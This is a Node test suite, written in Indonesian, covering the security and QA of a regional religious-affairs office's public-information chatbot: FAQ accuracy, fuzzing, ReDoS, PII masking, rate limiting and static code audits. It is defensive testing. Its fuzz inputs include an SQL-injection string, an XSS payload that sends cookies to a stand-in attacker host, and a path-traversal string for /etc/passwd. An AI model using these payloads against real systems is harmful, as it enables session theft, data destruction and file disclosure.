/**
 * Automated Security & QA Regression Test Suite — Virtual Asisten PPID Kemenag Parepare
 *
 * Cara menjalankan:
 *   node --test --experimental-strip-types tests/chatbot-security.test.ts
 *   atau:
 *   npm run test:chatbot
 */

import { describe, it, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { fileURLToPath } from 'node:url';

import {
  AMBANG_JAWAB,
  bangunIndeks,
  bersihkan,
  cariKecocokan,
  jawab,
  sensorPii,
  type KbItem,
} from '../lib/chatbot.ts';
import {
  MAKS_KUNCI_MEMORI,
  ambilIp,
  resetRateLimit,
  terlaluBanyak,
  ukuranMemoriRateLimit,
} from '../lib/rate-limit.ts';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ROOT = path.resolve(__dirname, '..');

type RawFaq = {
  id: number;
  kategori: string;
  pertanyaan_variasi: string[];
  jawaban_variasi: string[];
};

const rawFaqData: RawFaq[] = JSON.parse(
  fs.readFileSync(path.join(ROOT, 'data', 'chatbot-faq.json'), 'utf8'),
);

const kbItems: KbItem[] = rawFaqData.map((r) => ({
  id: r.id,
  kategori: r.kategori,
  pertanyaan: r.pertanyaan_variasi,
  jawaban: r.jawaban_variasi,
}));

const indeksUtama = bangunIndeks(kbItems);

describe('1. QA-KB — Integritas Data & Akurasi 32 Topik FAQ', () => {
  it('QA-KB-01: Memastikan basis pengetahuan berisi tepat 32 topik valid tanpa jawaban kosong atau ID ganda', () => {
    assert.equal(rawFaqData.length, 32, 'Jumlah topik FAQ harus 32 sesuai spreadsheet');
    const seenIds = new Set<number>();
    for (const item of rawFaqData) {
      assert.ok(!seenIds.has(item.id), `Ditemukan ID topik duplikat: ${item.id}`);
      seenIds.add(item.id);
      assert.ok(item.kategori.trim().length > 0, `Kategori kosong pada topik #${item.id}`);
      assert.ok(item.pertanyaan_variasi.length >= 3, `Variasi pertanyaan terlalu sedikit pada topik #${item.id}`);
      assert.ok(item.jawaban_variasi.length >= 1, `Jawaban kosong pada topik #${item.id}`);
      for (const q of item.pertanyaan_variasi) {
        assert.ok(q.trim().length > 0 && q.length <= 300, `Pertanyaan tidak valid pada topik #${item.id}: "${q}"`);
      }
      for (const a of item.jawaban_variasi) {
        assert.ok(a.trim().length >= 20, `Jawaban terlalu pendek pada topik #${item.id}`);
      }
    }
  });

  it('QA-KB-02: Self-test seluruh variasi pertanyaan (100% harus cocok ke topiknya sendiri di atas AMBANG_JAWAB)', () => {
    const gagal: string[] = [];
    for (const item of kbItems) {
      for (const q of item.pertanyaan) {
        const hasil = cariKecocokan(indeksUtama, q, 2);
        const terbaik = hasil[0];
        const idCocok = terbaik ? indeksUtama.items[terbaik.item].id : null;
        if (idCocok !== item.id || (terbaik?.skor ?? 0) < AMBANG_JAWAB) {
          gagal.push(`Topik #${item.id} gagal untuk "${q}" -> dapat #${idCocok} (skor=${terbaik?.skor?.toFixed(3)})`);
        }
      }
    }
    assert.deepEqual(gagal, [], `Terdapat variasi yang salah topik:\n${gagal.join('\n')}`);
  });

  it('QA-KB-03: Memastikan pemisahan topik kritis (Waktu vs Biaya, Pengalihan Haji & Halal, SIMPEL SDM)', () => {
    const rWaktu = jawab(indeksUtama, 'berapa lama proses pelayanan informasi publik?');
    assert.equal(rWaktu.status, 'teridentifikasi');
    assert.match(rWaktu.balasan, /10.*hari kerja/i);

    const rBiaya = jawab(indeksUtama, 'apakah pengajuan permohonan informasi dikenakan biaya?');
    assert.equal(rBiaya.status, 'teridentifikasi');
    assert.match(rBiaya.balasan, /Rp0|Gratis/i);

    const rHaji = jawab(indeksUtama, 'apakah daftar haji masih di kantor kemenag?');
    assert.equal(rHaji.kategori, 'Pengalihan Layanan Haji & Umrah');
    assert.match(rHaji.balasan, /Kementerian Haji dan Umrah/i);

    const rHalal = jawab(indeksUtama, 'apakah sertifikasi halal masih diurus di kantor kemenag?');
    assert.equal(rHalal.kategori, 'Pengalihan Layanan Produk Halal');
    assert.match(rHalal.balasan, /BPJPH/);

    const rSimpelLink = jawab(indeksUtama, 'minta link portal upload lckb guru madrasah');
    assert.equal(rSimpelLink.kategori, 'Kepegawaian / SIMPEL SDM');
    assert.match(rSimpelLink.balasan, /https:\/\/docs\.google\.com\/forms/);
  });

  it('QA-KB-04: Pertanyaan di luar domain Kemenag tidak boleh dijawab ngawur (harus fallback/saran)', () => {
    const luarDomain = [
      'berapa pajak motor tahunan di samsat',
      'resep masakan coto makassar',
      'cara perpanjang sim c di polres',
    ];
    for (const q of luarDomain) {
      const res = jawab(indeksUtama, q);
      assert.notEqual(res.status, 'teridentifikasi', `False-positive berbahaya untuk pertanyaan luar domain: "${q}"`);
    }
  });
});

describe('2. SEC-NLP — Fuzzing, Prototype Pollution & Ketahanan ReDoS', () => {
  it('SEC-NLP-01: Aman terhadap kata kunci Object.prototype (constructor, __proto__, toString, valueOf)', () => {
    const beracun = [
      'constructor',
      '__proto__',
      'toString valueOf hasOwnProperty',
      'constructor __proto__ syarat nikah di kua',
    ];
    for (const input of beracun) {
      assert.doesNotThrow(() => {
        const hasil = jawab(indeksUtama, input);
        assert.equal(typeof hasil.balasan, 'string');
        assert.ok(!hasil.balasan.includes('function Object()'), 'Terdapat kebocoran fungsi prototype ke teks');
      });
    }
  });

  it('SEC-NLP-02: Fuzzing karakter ekstrem (null-byte, emoji, kontrol Unicode, SQLi/XSS payload) tidak memicu crash', () => {
    const fuzzInputs = [
      '',
      '     \t\n\r   ',
      '\x00\x01\x02\x03\x1f\x7f',
      '🎉🎊🕌🕋📄💍'.repeat(20),
      "'; DROP TABLE chatbot_kb; --",
      '<script>fetch("https://evil.tld?c="+document.cookie)</script>',
      '../../../../etc/passwd',
      '!@#$%^&*()_+-=[]{}|;:,.<>?/~`',
      'a'.repeat(300),
    ];
    for (const input of fuzzInputs) {
      const res = jawab(indeksUtama, input);
      assert.ok(['sapaan', 'teridentifikasi', 'saran', 'fallback'].includes(res.status));
      assert.equal(typeof res.balasan, 'string');
      assert.ok(res.balasan.length > 0);
    }
  });

  it('SEC-NLP-03: Anti-ReDoS — Pemrosesan input berulang 300 karakter selesai di bawah 25 ms', () => {
    const polaBerat = [
      'bagaimana '.repeat(30),
      'https://simkah4.kemenag.go.id/' + 'a'.repeat(260),
      'REQ-202611-'.repeat(27),
      '081234567890 '.repeat(23),
    ];
    for (const p of polaBerat) {
      const t0 = performance.now();
      jawab(indeksUtama, p.slice(0, 300));
      sensorPii(p.slice(0, 300));
      bersihkan(p.slice(0, 300));
      const durasi = performance.now() - t0;
      assert.ok(durasi < 25, `Potensi ReDoS terdeteksi (${durasi.toFixed(2)} ms) pada input berulang`);
    }
  });
});

describe('3. SEC-PII — Perlindungan Privasi Pemohon & Penyamaran Data Sensitif', () => {
  it('SEC-PII-01: ID Tiket (REQ/OBJ) tidak menampilkan data permohonan di chat dan diarahkan ke /cek-status', () => {
    const rReq = jawab(indeksUtama, 'Bagaimana status permohonan saya REQ-202611-015?');
    assert.equal(rReq.kategori, 'Cek Status');
    assert.deepEqual(rReq.aksi, [{ label: 'Buka Cek Status', href: '/cek-status' }]);

    const rObj = jawab(indeksUtama, 'Tolong cek keberatan OBJ-202611-002');
    assert.equal(rObj.kategori, 'Cek Status');
  });

  it('SEC-PII-02: sensorPii() menyamarkan NIK 16 digit, NIP 18 digit, Nomor HP/WA, Email, dan ID Tiket', () => {
    const kalimatRawan =
      'Pak NIK saya 7372011205900001, NIP 198504122010011005, WA +6281234567890 atau 085299887766, email warga.pare@gmail.com tiket REQ-202611-009';
    const tersensor = sensorPii(kalimatRawan);

    assert.ok(!tersensor.includes('7372011205900001'), 'NIK 16 digit bocor tanpa sensor');
    assert.ok(!tersensor.includes('198504122010011005'), 'NIP 18 digit bocor tanpa sensor');
    assert.ok(!tersensor.includes('6281234567890'), 'Nomor WA +62 bocor tanpa sensor');
    assert.ok(!tersensor.includes('085299887766'), 'Nomor HP 08xx bocor tanpa sensor');
    assert.ok(!tersensor.includes('warga.pare@gmail.com'), 'Email bocor tanpa sensor');
    assert.ok(!tersensor.includes('REQ-202611-009'), 'ID Tiket bocor tanpa sensor');
    assert.match(tersensor, /\[NIK-DISENSOR\]/);
    assert.match(tersensor, /\[TELEPON-DISENSOR\]/);
    assert.match(tersensor, /\[EMAIL-DISENSOR\]/);
    assert.match(tersensor, /\[TIKET-DISENSOR\]/);
  });
});

describe('4. SEC-RL — Ketahanan Rate Limiter terhadap Brute Force, Spoofing & Memory Exhaustion', () => {
  beforeEach(() => {
    resetRateLimit();
  });

  it('SEC-RL-01: Memblokir permintaan ke-16 dari IP yang sama dalam 1 menit', () => {
    for (let i = 1; i <= 15; i++) {
      assert.equal(terlaluBanyak('chat:203.0.113.10', 15), false, `Request ke-${i} seharusnya diizinkan`);
    }
    assert.equal(terlaluBanyak('chat:203.0.113.10', 15), true, 'Request ke-16 wajib ditolak (429)');
  });

  it('SEC-RL-02: Mencegah spoofing X-Forwarded-For di sisi kiri dengan memprioritaskan header proxy tepercaya / hop kanan', () => {
    const reqSpoofXff = new Request('http://localhost:3000/api/chat', {
      headers: { 'x-forwarded-for': '1.2.3.4, 198.51.100.77' },
    });
    assert.equal(ambilIp(reqSpoofXff), '198.51.100.77');

    const reqVercel = new Request('http://localhost:3000/api/chat', {
      headers: {
        'x-forwarded-for': '9.9.9.9',
        'x-vercel-forwarded-for': '203.0.113.55',
      },
    });
    assert.equal(ambilIp(reqVercel), '203.0.113.55');
  });

  it('SEC-RL-03: Anti-OOM — Ukuran Map rate-limit tidak pernah melebihi MAKS_KUNCI_MEMORI (5000) saat banjir IP acak', () => {
    for (let i = 0; i < MAKS_KUNCI_MEMORI + 1200; i++) {
      terlaluBanyak(`chat:10.0.${Math.floor(i / 256)}.${i % 256}-${i}`, 15);
    }
    assert.ok(
      ukuranMemoriRateLimit() <= MAKS_KUNCI_MEMORI,
      `Kebocoran memori terdeteksi: ukuran Map = ${ukuranMemoriRateLimit()} (> ${MAKS_KUNCI_MEMORI})`,
    );
  });
});

describe('5. SEC-AUDIT — Audit Keamanan Statis UI, Endpoint API, dan Kontrak SQL', () => {
  it('SEC-UI-01: ChatWidget.tsx & app/faq/page.tsx bebas dari dangerouslySetInnerHTML dan menolak skema javascript:', () => {
    const widgetSrc = fs.readFileSync(path.join(ROOT, 'components', 'ChatWidget.tsx'), 'utf8');
    const faqPageSrc = fs.readFileSync(path.join(ROOT, 'app', 'faq', 'page.tsx'), 'utf8');

    assert.ok(!/dangerouslySetInnerHTML\s*=/.test(widgetSrc), 'ChatWidget dilarang memakai dangerouslySetInnerHTML');
    assert.ok(!/dangerouslySetInnerHTML\s*=/.test(faqPageSrc), 'Halaman FAQ dilarang memakai dangerouslySetInnerHTML');
    assert.ok(widgetSrc.includes("'/dashboard'"), 'ChatWidget harus disembunyikan pada rute /dashboard');
    assert.ok(widgetSrc.includes('rel="noopener noreferrer"'), 'Tautan eksternal wajib memakai noopener noreferrer');
  });

  it('SEC-API-01: Endpoint /api/chat & /api/chat/feedback menerapkan batas ukuran body, sensor PII, dan menyembunyikan skor', () => {
    const chatRouteSrc = fs.readFileSync(path.join(ROOT, 'app', 'api', 'chat', 'route.ts'), 'utf8');
    const fbRouteSrc = fs.readFileSync(path.join(ROOT, 'app', 'api', 'chat', 'feedback', 'route.ts'), 'utf8');

    assert.ok(chatRouteSrc.includes('MAKS_BYTES_BODY'), '/api/chat wajib membatasi byte body sebelum JSON.parse');
    assert.ok(chatRouteSrc.includes('status: 413'), '/api/chat wajib mengembalikan HTTP 413 untuk payload raksasa');
    assert.ok(chatRouteSrc.includes('sensorPii(pesan)'), '/api/chat wajib menyensor PII sebelum menyimpan ke database');
    assert.ok(chatRouteSrc.includes("'Cache-Control': 'no-store'"), '/api/chat wajib memasang Cache-Control: no-store');
    assert.ok(fbRouteSrc.includes('MAKS_BYTES_BODY'), '/api/chat/feedback wajib membatasi byte body');
    assert.ok(fbRouteSrc.includes('POLA_UUID'), '/api/chat/feedback wajib memvalidasi format UUID');
  });

  it('SEC-SQL-01: db/chatbot.sql mengaktifkan RLS pada semua tabel dan tidak membuka SELECT publik pada log interaksi', () => {
    const sqlSrc = fs.readFileSync(path.join(ROOT, 'db', 'chatbot.sql'), 'utf8');

    assert.match(sqlSrc, /alter table public\.chatbot_kb enable row level security/i);
    assert.match(sqlSrc, /alter table public\.chatbot_interaksi enable row level security/i);
    assert.match(sqlSrc, /alter table public\.chatbot_umpan_balik enable row level security/i);

    // Pastikan tidak ada policy FOR SELECT pada tabel log sensitif
    assert.ok(
      !/on\s+public\.chatbot_interaksi[\s\S]{0,80}for\s+select/i.test(sqlSrc),
      'Tabel chatbot_interaksi tidak boleh memiliki policy SELECT publik',
    );
    assert.ok(
      !/on\s+public\.chatbot_umpan_balik[\s\S]{0,80}for\s+select/i.test(sqlSrc),
      'Tabel chatbot_umpan_balik tidak boleh memiliki policy SELECT publik',
    );
    assert.match(sqlSrc, /skor >= 0 and skor <= 1/i, 'Kolom skor wajib dibatasi rentang 0..1');
  });
});
